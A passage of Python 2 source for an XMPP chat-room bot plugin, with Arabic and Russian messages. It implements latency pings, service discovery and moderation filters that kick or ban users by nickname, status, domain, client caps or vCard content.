        s2s = min(TURBO_PING[jid]['s2s']) - bot#getMedian(TURBO_PING[jid]['s2s']) - bot
        if s2s<0:
            s2s=0.00
    rez = round((l-bot)-s2s, 3)
    
    rep = ('\n- '+str(rez)+u'...\n' if rez>0 else Xping[12])
    mp = (min(TURBO_PING[jid]['jid'])-bot)-s2s
    rep += Xping[13]+str(min(TURBO_PING[jid]['jid']))+Xping[21]+str(max(TURBO_PING[jid]['jid']))+Xping[22]
    rep += Xping[14]+str(len(TURBO_PING[jid]['jid']))+Xping[20]+str(round(l, 3))+Xping[19]
    rep += Xping[15]+str(round(bot, 2))+Xping[18]
    rep += Xping[16]+s[3].split('@')[1]+u' : '+str(round(s2s, 2))+Xping[19]
    rep += Xping[17]+str(round(l, 3))+' - '+str(bot)+') - '+str(round(s2s, 2))+' = '+str(rez)+'\n'
    res = (l-bot)-s2s
    #if res < 0:
    #    if usr in TRB_BUF.keys():
    #        del TRB_BUF[usr]
    #        reply(t, s, s[2]+' : '+u'Что-то глюкнуло!'+('\nPING JID: '+', '.join([str(x) for x in TURBO_PING[jid]['jid']])+'\nPING BOT: '+', '.join([str(x) for x in TURBO_PING[jid]['bot']]) if len(TURBO_PING[jid]['bot'])>1 and len(TURBO_PING[jid]['jid'])>1 else ''))
    #    return
    rep +=u'- ;-)'
    if res <= 0.1:
        rep+=Xping[23]
    if res <= 0.6 and res> 0.1:
        rep+=Xping[24]
    if res <= 1.1 and res>0.6:
        rep+=Xping[25]
    if res <=2.2 and res>1.1:
        rep+=Xping[26]
    if res <=5.5 and res>2.2:
        rep+=Xping[27]
    if res <=8.8 and res>5.5:
        rep+=Xping[28]
    if res >8.8:
        rep+=Xping[29]
    if usr in TRB_BUF.keys():
        del TRB_BUF[usr]
        

#register_command_handler(hnd_turboping, 'سرعة', ['все'], 0, 'Проверяет пинг указаного адреса в течении минуты, выводит медиану, максимальное и минимально значение.', 'турбопинг', ['турбопинг'])
#register_command_handler(hnd_turbo_info, 'турбоинфа', ['все'], 0, 'Журнал турбопинга', 'турбоинфа', ['турбоинфа'])


def turboping_handler_(jid, i, x):
    global TURBO_PING
    global TURBO_SERVER
    
    if x['type'] == 'result':
        t = time.time()
        
        if int(x['id']) in P_VAR['bot']:
            TURBO_PING[jid]['bot'].append(round(t-i, 3))
        if int(x['id']) in P_VAR['s2s']:
            TURBO_PING[jid]['s2s'].append(round(t-i, 3))
        if int(x['id']) in P_VAR['jid']:
            TURBO_PING[jid]['jid'].append(round(t-i, 3))
    else:
        pass


def getMedian(numericValues):
    theValues = sorted(numericValues)
    if len(theValues) % 2 == 1:
        return theValues[(len(theValues)+1)/2-1]
    else:
        lower = theValues[len(theValues)/2-1]
        upper = theValues[len(theValues)/2]
    return (float(lower + upper)) / 2
    


def ping_handler(t, s, p):
    if s[0].isdigit():
        reply(t, s, s[2]+' : '+u'Понг')
        return
    def errping(x, t, s):
        try:
            err = re.findall('\'(.*?)\'',x.getErrorMessage())
            if not err:
                err = x.getErrorMessage()
            else:
                err = err[0]
        except:
            err = str()
        reply(t, s, s[2]+' : '+u'Сервер ответил ошибкой: '+err)
    if t == 'irc':
        if s[0] in IRC_PING.keys():
            reply(t, s, s[2]+' : '+u'Запрос выполняется')
            return
        if s[1]!=IRC_NICK:
            IRC_PING[s[0]] = s[1]
        else:
            IRC_PING[s[0]] = s[0]
        IRC.ping(ircn(s[0]))
        return
    jid = s[1]+'/'+s[2]
    if p:
        if s[1] in GROUPCHATS and p in GROUPCHATS[s[1]]:
            jid = s[1]+'/'+p
        else:
            jid = p
    packet = xmlstream.IQ(CLIENTS[s[3]], 'get')#IQ
    packet.timeout = 20
    packet.addElement('query', 'jabber:iq:version')
    packet['id'] = str(random.randrange(1,9999))
    packet['to'] = jid
    #packet.addCallback(ping_result_handler, t, s, p, time.time())
    #reactor.callFromThread(packet.send, jid)
    def sender(packet, t, s, p):
        d = packet.send()
        d.addErrback(errping, t, s)
        d.addCallback(ping_result_handler, t, s, p, time.time())
            
    reactor.callFromThread(sender, packet, t, s, p)
    
    



def ping_result_handler(x, type, s, p, i):#last x arg, first type to old method
    add=''
    if not hasattr(x, '__getitem__'):
        return
    ERROR={'400':Xdisco[5],'401':Xdisco[5],'402':Xdisco[5],'403':Xdisco[5],'404':Xdisco[5],'405':Xdisco[5],'406':Xdisco[5],'407':Xdisco[5],'408':Xdisco[5],'409':Xdisco[5],'500':Xdisco[5],'501':Xdisco[5],'503':Xdisco[5],'504':Xdisco[5]}
    if x['type'] == 'error':
        try: code = [c['code'] for c in x.children if (c.name=='error')]
        except: code = []
        if ' '.join(code) in ERROR: add=ERROR[' '.join(code)]
        reply(type, s, s[2]+' : '+u'Не пингуется. '+' '.join(code)+' '+add)
        return
    elif x['type'] == 'result':
        t = time.time()
        rep = Xping[30]
        if p:
                rep += p
        else:
                rep += u'тебя'
        rep+=u' '+str(round(t-i, 3))+u' секунд'
        reply(type, s, s[2]+' : '+rep)

def disco_handler(t, s, p):
    if p:
        if p.count(' '):
            n = p.split()
            p, grep = n[0], n[1]
        else:
            p, grep = p, ' '
        if not p.count('.'):
            p=p+Xdisco[1]
        packet = IQ(CLIENTS[s[3]], 'get')
        packet.addElement('query', 'http://jabber.org/protocol/disco#items')
        packet.addCallback(disco_result_handler_a, t, s, p, grep)
        reactor.callFromThread(packet.send, p)
    else: reply(t, s, s[2]+' : '+Xdisco[2])

def disco_result_handler_a(t, s, p, grep, x):
    if x['type'] == 'result':
        query = element2dict(x)['query']
        query = [i.attributes for i in query.children if i.__class__==domish.Element]
        if p.count('conference.') or p.count('chat.') or p.count('muc.'):
            if p.count('@'):
                r = [i.get('name') for i in query]
                r.sort()
            else:
                r = []
                for i in query:
                    try: g = re.search('^(.+)\(([0-9]+)\)$', i['name']).groups()
                    except: g = (i['name'], '0')
                    if int(g[1]) < 99: r.append((g[0], i['jid'], g[1]))
                r.sort(lambda x, y: cmp(int(y[2]), int(x[2])))
                r = ['%s - %s (%s)' % i for i in r]
                ###r = r[:100]
        else:
            r = [i['jid'] for i in query]
            r.sort()
        if r: reply(t, s, s[2]+' : '+Xdisco[3]+show_list(r, grep))
        else: reply(t, s, s[2]+' : '+u'Blank disc!')
    elif x['type'] == 'error':
        code, add = [], ''
        ERROR={'400':u'رمز الخطأ','401':u'رمز الخطأ','402':u'رمز الخطأ','403':u'رمز الخطأ','404':u'رمز الخطأ','405':u'رمز الخطأ','406':u'رمز الخطأ','407':u'رمز الخطأ','408':u'رمز الخطأ','409':u'رمز الخطأ','500':u'رمز الخطأ','501':u'رمز الخطأ','503':u'رمز الخطأ','504':u'رمز الخطأ'}
        try: code = [c['code'] for c in x.children if (c.name=='error')]
        except: pass
        if ''.join(code) in ERROR: add=ERROR[' '.join(code)]
        reply(t, s, s[2]+' : '+Xdisco[4]+' '.join(code)+' '+add)
        return

def show_list(seq, grep=None, empty='[empty list]'):
 if len(seq) == 1: return seq[0]
 else:
  r = ''
  for i in range(len(seq)):
   r += '%s) %s\n' % (i+1, seq[i])
  if grep: r = '\n'.join([i for i in r.split('\n') if i.lower().count(grep.lower())])
  if not r: r = empty
  return r

#############################
import time
import datetime
from time import gmtime, strftime
from threading import Timer


USER_PING = {}

def join_user_ping(g, n, r, a, cljid):
    global USER_PING
    if not g in USER_PING or not g in GROUPCHATS or get_bot_nick(g)==n:
        return
    if 'timel' in USER_PING[g] and 'limit' in USER_PING[g] and 'now' in USER_PING[g]:
        if time.time() - USER_PING[g]['timel']<60:
            USER_PING[g]['now']+=1
            USER_PING[g]['timel'] = time.time()
            if USER_PING[g]['now']>USER_PING[g]['limit']:
                if a in ['participant']:
                    room_access3(cljid, g, 'role', 'visitor', 'nick', n)
                return
        USER_PING[g]['timel'] = time.time()
        if USER_PING[g]['now']!=0: USER_PING[g]['now'] = 0
    jid=g+'/'+n
    if a in ['participant','visitor']:
        if a==u'participant':
            room_access3(cljid, g, 'role', 'visitor', 'nick', n)
        packet = IQ(CLIENTS[cljid], 'get')
        packet.addElement('query', 'jabber:iq:version')
        packet.addCallback(user_ping_result, g, n, cljid)
        reactor.callFromThread(packet.send, jid)
        

def user_ping_result(g, n, cljid, x):
        if g in USER_PING:
            t = USER_PING[g].get('limit',3)
            time.sleep(t)
            room_access3(cljid, g, 'role', 'participant', 'nick', n)

def user_ping_init(cljid):
    try: db = eval(read_file(USER_PING_FILE))
    except:
        #write_file(USER_PING_FILE, '{}')
        db = {}
    global USER_PING
    USER_PING = db.copy()

def hnd_user_ping(t, s, p):
    if not s[1] in GROUPCHATS: return
    if not p:
        reply(t, s, s[2]+' : '+Xvip[1])
        return
    if p=='تعطيل'.decode('utf8'):
        if not s[1] in USER_PING:
            reply(t, s, s[2]+' : '+Xvip[2])
            return
        del USER_PING[s[1]]
        #write_file(USER_PING_FILE, str(USER_PING))
        reply(t, s, s[2]+' : '+Xvip[3])
        return
    if p==''.decode('utf8'):
        if s[1] in USER_PING:
            reply(t, s, s[2]+' : '+Xvip[4])
            return
        USER_PING[s[1]]={'limit':0,'now':0,'time':time.time()}
        #write_file(USER_PING_FILE, str(USER_PING))
        reply(t, s, s[2]+' : '+Xvip[5])
        return
    if p.split() and p.split()[0] == u'تفعيل'.decode('utf8') and p.split()[1].isdigit():
        USER_PING[s[1]]={'limit':int(p.split()[1]),'now':0,'timel':time.time()}
        #write_file(USER_PING_FILE, str(USER_PING))
        reply(t, s, s[2]+' : '+Xvip[6]+p.split()[1])
    if p.split() and p.split()[0] == u'time2' and p.split()[1].isdigit():
        if not s[1] in USER_PING:
            USER_PING[s[1]]={}
        USER_PING[s[1]]['timer']=int(p.split()[1])
        #write_file(USER_PING_FILE, str(USER_PING))
        reply(t, s, s[2]+' : '+Xvip[7])

register_join_handler(join_user_ping)
register_stage0_init(user_ping_init)
register(hnd_user_ping, Xvip[0], 30)
register(disco_handler, Xdisco[0], 11)
register(hnd_turboping, Xping[0], 11)
register(hnd_turboping, Xping[1], 11)
#السرعة و التجسس
######################################################
######################################################
def Check1vCard(data):
        for x in vCardBad:
                if x in data:
                        return True
        return False
def banos55_join(g, n, r, afl, cljid):
        if "off" not in Filter_vCard:
                packet = IQ(CLIENTS[cljid], 'get')
                packet.addElement('vCard', 'vcard-temp')
                packet.addCallback(vcard_result_handlerg1, g, n, cljid)
                reactor.callFromThread(packet.send, g+'/'+n)

def vcard_result_handlerg1(g, n, cljid, x):
        if x['type'] == 'result':
                try: vcard = parse_vcard(element2dict(x)['vCard'])
                except: return
                r = ""
                for i in vcard.keys():
                        q = i.split('/')
                        q = [j for j in q if j in r]
                        if (not q and not('*' in r)) or i.count('BINVAL'): vcard.pop(i)
                res = [vcard[i] for i in vcard.keys() if vcard[i].strip()]
                if Check1vCard(res):
                        room_access(cljid, g, get_true_jid(g+'/'+n))

register_join_handler(banos55_join)
					
######################################################
######################################################
#ارتباطات مع اكل و فلاتر
XMSG5 = Xacl[76] 
XMSG11= Xacl[78] 
XMSG12 = Xacl[77] 
XMSG1= Xacl[34]   
XMSG2 = Xacl[31]
XMSG9 = Xacl[67]  
XMSG10 = Xacl[66]  



def hnd_new1(x, cljid):
    try: hnd_new2(x, cljid)
    except: pass
def hnd_new2(x, cljid):
 jid = x['from'].split('/')
 groupchat = jid[0]
 nick = x['from'][len(groupchat)+1:]
 s = [groupchat+'/'+nick, groupchat, nick, cljid]    
 _x = [i for i in x.children if (i.name=='x') and (i.uri=='http://jabber.org/protocol/muc#user')][0]
 _item = [i for i in _x.children if i.name=='item'][0]
 jid1 = _item['jid']
 resource = jid1.split("/")[1]
 if not groupchat in BANRES:
  BANRES[groupchat]={}                
 for x in BANRES[groupchat].keys():
   if x in resource:
    if "طرد".decode('utf8') in BANRES[groupchat][x].keys() :
     filter_melody1 (s, "".join(BANRES[groupchat][x]["طرد".decode('utf8')].keys()), 'role', 'none')
    if "فصل".decode('utf8') in BANRES[groupchat][x].keys() :
     filter_melody1 (s, "".join(BANRES[groupchat][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')   
 for x in GBANRES:
   if x in resource:
    if "طرد".decode('utf8') in GBANRES[x].keys() :
     filter_melody1 (s, "".join(GBANRES[x]["طرد".decode('utf8')].keys()), 'role', 'none')
    if "فصل".decode('utf8') in GBANRES[x].keys() :
     filter_melody1 (s, "".join(GBANRES[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')   	 
 hnd_new1(groupchat, nick, afl, role, cljid)
register_presence_handler(hnd_new1)
#####
def checkstatus(data, groupchat):
        global BANST
        if not groupchat in BANST or not BANST[groupchat].keys():
                return
        for x in BANST[groupchat].keys():
                if x in data:
                        return True
        return False
def checkstatusall(data, groupchat):
        global BADall
        if not groupchat in BADall or not BADall[groupchat].keys():
                return
        for x in BADall[groupchat].keys():
                if x in data:
                        return True
        return False
def checkstatusx(data):       
        global GBANST
        for x in GBANST:
                if x in data:
                        return True
        return False
def checkstatusxall(data):       
        global GBADall
        for x in GBADall:
                if x in data:
                        return True
        return False
################OS
def Nick_nawrsx1(nick):
        global GBADNICK      
        body1=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in GBADNICK[groupchat].keys():
                if x in body1:
                        return True
        return False
def Nick_nawrs1(nick,groupchat):
        global BADNICK
        if not groupchat in BADNICK or not BADNICK[groupchat].keys():
                return        
        body1=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in BADNICK[groupchat].keys():
                if x in body1:
                        return True
        return False
def Nick_nawrsx2(nick):
        global GBADall     
        body1=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in GBADall:
                if x in body1:
                        return True
        return False
def Nick_nawrs2(nick,groupchat):
        global BADall
        if not groupchat in BADall or not BADall[groupchat].keys():
                return        
        body1=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in BADall[groupchat].keys():
                if x in body1:
                        return True
        return False 
		
FILTER_MEMBER ={}		

def hnd_filter_prs_melody(prs, cljid):

 try:         
    try: jid = prs['from'].split('/')
    except: return
    groupchat = jid[0]
    nick = prs['from'][len(groupchat)+1:]
    
    if groupchat in GROUPCHATS and nick == get_bot_nick(groupchat):
        return
    if groupchat not in GROUPCHATS:
        return
        
    try: type = prs['type']
    except: type = None

    s = [groupchat+'/'+nick, groupchat, nick, cljid]
            
    jid = get_true_jid(groupchat+'/'+nick)
    
    domain = jid.split("@")[1].split("/")[0]   
    user = jid.split("@")[0]  
    
    if not groupchat in BANST:
        BANST[groupchat]={}
    if not groupchat in BANCAPS:
        BANCAPS[groupchat]={}
    if not groupchat in BANDO:
        BANDO[groupchat]={}
    if not groupchat in BANJID:
        BANJID[groupchat]={}
    if not groupchat in BADNICK:
        BADNICK[groupchat]={}
    if not groupchat in ROLEX:
        ROLEX[groupchat]={} 		
    try: caps1 = [i for i in prs.children if i.name=='c'][0]
    except: caps1 = ""	
    try: caps = caps1['node']
    except: caps  = ""

    try: status = [i for i in prs.children if i.name=='status'][0].children[0]
    except: status = ""
    try:
                _x = [i for i in prs.children if (i.name=='x') and (i.uri == 'http://jabber.org/protocol/muc#user')][0]
                _item = [i for i in _x.children if i.name=='item'][0]
                try: afl = _item['affiliation']
                except: pass
                try: role = _item['role']
                except: pass
                try: code = ''.join([i['code'] for i in _x.children if i.name=='status'])
                except: pass
                try: reason = [i for i in _item.children if i.name=='reason'][0].children[0]
                except: pass
    except: pass
    
    #CAPS	
    for x in BANCAPS[groupchat].keys():
     if x in caps and "فصل".decode('utf8') in BANCAPS[groupchat][x].keys():
      filter_melody1 (s, "".join(BANCAPS[groupchat][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
    for x in BANCAPS[groupchat].keys():
     if x in caps and "طرد".decode('utf8') in BANCAPS[groupchat][x].keys():
      filter_melody1 (s, "".join(BANCAPS[groupchat][x]["طرد".decode('utf8')].keys()), 'role', 'none')
    for x in GBANCAPS:
     if x in caps and "فصل".decode('utf8') in GBANCAPS[x].keys():
      filter_melody1 (s, "".join(GBANCAPS[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
    for x in GBANCAPS:
     if x in caps and "طرد".decode('utf8') in GBANCAPS[x].keys():
      filter_melody1 (s, "".join(GBANCAPS[x]["طرد".decode('utf8')].keys()), 'role', 'none')
	  
    #status  
    if checkstatus(status, groupchat) :        
        for x in BANST[groupchat].keys():
               if x in status:
                        if "طرد".decode('utf8') in BANST[groupchat][x].keys() :
                                filter_melody1 (s, "".join(BANST[groupchat][x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in BANST[groupchat][x].keys() :
                                filter_melody1 (s, "".join(BANST[groupchat][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')    
                        else: pass
    if checkstatusall(status, groupchat) :        
        for x in BADall[groupchat].keys():
               if x in status:
                        if "طرد".decode('utf8') in BADall[groupchat][x].keys() :
                                filter_melody1 (s, "".join(BADall[groupchat][x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in BADall[groupchat][x].keys() :
                                filter_melody1 (s, "".join(BADall[groupchat][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')    
                        else: pass                        
    if checkstatusx(status) :        
        for x in GBANST:
               if x in status:                     
                        if "طرد".decode('utf8') in GBANST[x].keys() :
                                filter_melody1 (s, "".join(GBANST[x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in GBANST[x].keys() :
                                filter_melody1 (s, "".join(GBANST[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
                        else: pass
    if checkstatusxall(status) :        
        for x in GBADall:
               if x in status:                     
                        if "طرد".decode('utf8') in GBADall[x].keys() :
                                filter_melody1 (s, "".join(GBADall[x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in GBADall[x].keys() :
                                filter_melody1 (s, "".join(GBADall[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
                        else: pass                           
	#DOMAIN					
    if domain in BANDO[groupchat].keys() and "فصل".decode('utf8') in BANDO[groupchat][domain].keys() :
                filter_melody1 (s, "".join(BANDO[groupchat][domain]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')               
    if domain in BANDO[groupchat].keys() and "طرد".decode('utf8') in BANDO[groupchat][domain].keys() :
                filter_melody1 (s, "".join(BANDO[groupchat][domain]["طرد".decode('utf8')].keys()), 'role', 'none')    
				
    if domain in GBANDO and "فصل".decode('utf8') in GBANDO[domain].keys() :
                filter_melody1 (s, "".join(GBANDO[domain]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')               
    if domain in GBANDO and "طرد".decode('utf8') in GBANDO[domain].keys() :
                filter_melody1 (s, "".join(GBANDO[domain]["طرد".decode('utf8')].keys()), 'role', 'none')  

		
    for x in BANJID[groupchat].keys():
                if x in user:
                        if "طرد".decode('utf8') in BANJID[groupchat][x].keys() :
                                filter_melody1 (s, "".join(BANJID[groupchat][x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in BANJID[groupchat][x].keys() :
                                filter_melody1 (s, "".join(BANJID[groupchat][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')   
			
    for x in GBANJID:
                if x in user:
                        if "طرد".decode('utf8') in GBANJID[x].keys() :
                                filter_melody1 (s, "".join(GBANJID[x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in GBANJID[x].keys() :
                                filter_melody1 (s, "".join(GBANJID[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast') 
	  								
    if Nick_nawrs1(nick,groupchat):  
        nick=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in BADNICK[s[1]].keys():
                if nick.count(x):
                        if "طرد".decode('utf8') in BADNICK[s[1]][x].keys() :
                                filter_melody1 (s, "".join(BADNICK[s[1]][x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in BADNICK[s[1]][x].keys() :
                                filter_melody1 (s, "".join(BADNICK[s[1]][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')                                
    if Nick_nawrsx1(nick): 
        nick=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in GBADNICK:
                if nick.count(x):
                        if "طرد".decode('utf8') in GBADNICK[x].keys() :
                                filter_melody1 (s, "".join(GBADNICK[x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in GBADNICK[x].keys() :
                                filter_melody1 (s, "".join(GBADNICK[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')

    if Nick_nawrs2(nick,groupchat):  
        nick=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in BADall[s[1]].keys():
                if nick.count(x):
                        if "طرد".decode('utf8') in BADall[s[1]][x].keys() :
                                filter_melody1 (s, "".join(BADall[s[1]][x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in BADall[s[1]][x].keys() :
                                filter_melody1 (s, "".join(BADall[s[1]][x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')                                
    if Nick_nawrsx2(nick): 
        nick=nick.replace('ـ','').replace(',','').replace(':','').replace('9','').replace('8','').replace('7','').replace('6','').replace('5','').replace('4','').replace('3','').replace('2','').replace('1','').replace(' ','').replace('.','').replace('ط›','').replace('~','').replace('"','').replace(']','').replace('[','').replace(')','').replace('(','').replace('>','').replace('<','').replace('طں','').replace('?','').replace('=','').replace('+','').replace('_','').replace('-','').replace('*','').replace('&','').replace('^','').replace('%','').replace('$','').replace('#','').replace('@','').replace('!','').replace('؟','').replace('?','').replace('0','').replace('،','')                           
        for x in GBADall:
                if nick.count(x):
                        if "طرد".decode('utf8') in GBADall[x].keys() :
                                filter_melody1 (s, "".join(GBADall[x]["طرد".decode('utf8')].keys()), 'role', 'none')
                        if "فصل".decode('utf8') in GBADall[x].keys() :
                                filter_melody1 (s, "".join(GBADall[x]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')									
                               
    if "member" in ROLEX[groupchat].keys() and "none" in ROLEX[groupchat]["member"].keys() and "member" in afl:
        time123="".join(ROLEX[s[1]]["member"]["none"].keys())    
        time.sleep(float(time123))    
        filter_memberx(s,"none")
    if "member" in ROLEX[groupchat].keys() and "طرد".decode('utf8') in ROLEX[groupchat]["member"].keys() and "member" in afl:   
        filter_melody1 (s, "".join(ROLEX[s[1]]["member"]["طرد".decode('utf8')].keys()), 'role', 'none')
    if "member" in ROLEX[groupchat].keys() and "فصل".decode('utf8') in ROLEX[groupchat]["member"].keys() and "member" in afl:  
        filter_melody1 (s, "".join(ROLEX[s[1]]["member"]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
    if "member" in ROLEX[groupchat].keys() and "visitor" in ROLEX[groupchat]["member"].keys() and "member" in afl:
        time1231="".join(ROLEX[s[1]]["member"]["visitor"].keys())    
        time.sleep(float(time1231))     
        filter_memberx(s,"none")        
        filter_moderatorxx(s,"visitor")        
  
    if "moderator" in ROLEX[groupchat].keys() and "none" in ROLEX[groupchat]["moderator"].keys() and "moderator" in role and "admin" not in afl:
        time12311="".join(ROLEX[s[1]]["moderator"]["none"].keys())    
        time.sleep(float(time12311))            
        filter_memberx(s,"none")            
        filter_moderatorxx(s,"participant")
    if "moderator" in ROLEX[groupchat].keys() and "طرد".decode('utf8') in ROLEX[groupchat]["moderator"].keys() and "moderator" in role and "admin" not in afl:
        filter_moderatorxx(s,"participant")            
        filter_melody1 (s, "".join(ROLEX[s[1]]["moderator"]["طرد".decode('utf8')].keys()), 'role', 'none')
    if "moderator" in ROLEX[groupchat].keys() and "فصل".decode('utf8') in ROLEX[groupchat]["moderator"].keys() and "moderator" in role and "admin" not in afl:
        filter_moderatorxx(s,"participant")            
        filter_melody1 (s, "".join(ROLEX[s[1]]["moderator"]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
    if "moderator" in ROLEX[groupchat].keys() and "member" in ROLEX[groupchat]["moderator"].keys() and "moderator" in role and "admin" not in afl:
        time123112="".join(ROLEX[s[1]]["moderator"]["member"].keys())    
        time.sleep(float(time123112))              
        filter_memberx(s,"member")          
        filter_moderatorxx(s,"participant")
    if "moderator" in ROLEX[groupchat].keys() and "visitor" in ROLEX[groupchat]["moderator"].keys() and "moderator" in role and "admin" not in afl:
        time1231121="".join(ROLEX[s[1]]["moderator"]["visitor"].keys())    
        time.sleep(float(time1231121))             
        filter_memberx(s,"none")            
        filter_moderatorxx(s,"visitor")        

    if "none" in ROLEX[groupchat].keys() and "member" in ROLEX[groupchat]["none"].keys() and "none" in afl:
        timwe="".join(ROLEX[s[1]]["none"]["member"].keys())    
        time.sleep(float(timwe))              
        filter_memberx(s,"member")
    if "none" in ROLEX[groupchat].keys() and "طرد".decode('utf8') in ROLEX[groupchat]["none"].keys() and "none" in afl:   
        filter_melody1 (s, "".join(ROLEX[s[1]]["none"]["طرد".decode('utf8')].keys()), 'role', 'none')
    if "none" in ROLEX[groupchat].keys() and "فصل".decode('utf8') in ROLEX[groupchat]["none"].keys() and "none" in afl:  
        filter_melody1 (s, "".join(ROLEX[s[1]]["none"]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
    if "none" in ROLEX[groupchat].keys() and "visitor" in ROLEX[groupchat]["none"].keys() and "none" in afl:
        timwe1="".join(ROLEX[s[1]]["none"]["visitor"].keys())    
        time.sleep(float(timwe1))             
        filter_moderatorxx(s,"visitor")

    if "visitor" in ROLEX[groupchat].keys() and "none" in ROLEX[groupchat]["visitor"].keys() and "visitor" in role:
        timwe2="".join(ROLEX[s[1]]["visitor"]["none"].keys())    
        time.sleep(float(timwe2))             
        filter_moderatorxx(s,"participant")
    if "visitor" in ROLEX[groupchat].keys() and "طرد".decode('utf8') in ROLEX[groupchat]["visitor"].keys() and "visitor" in role:  
        filter_melody1 (s, "".join(ROLEX[s[1]]["visitor"]["طرد".decode('utf8')].keys()), 'role', 'none')
    if "visitor" in ROLEX[groupchat].keys() and "فصل".decode('utf8') in ROLEX[groupchat]["visitor"].keys() and "visitor" in role:  
        filter_melody1 (s, "".join(ROLEX[s[1]]["visitor"]["فصل".decode('utf8')].keys()), 'affiliation', 'outcast')
    if "visitor" in ROLEX[groupchat].keys() and "member" in ROLEX[groupchat]["visitor"].keys() and "visitor" in role:
        timwe3="".join(ROLEX[s[1]]["visitor"]["member"].keys())    
        time.sleep(float(timwe3))     		
        filter_memberx(s,"member")
        
    if "no" not in FILTER_FASTJOIN_MEMBER:                 
     if not groupchat in FILTER_MEMBER.keys():
      FILTER_MEMBER[groupchat]={}
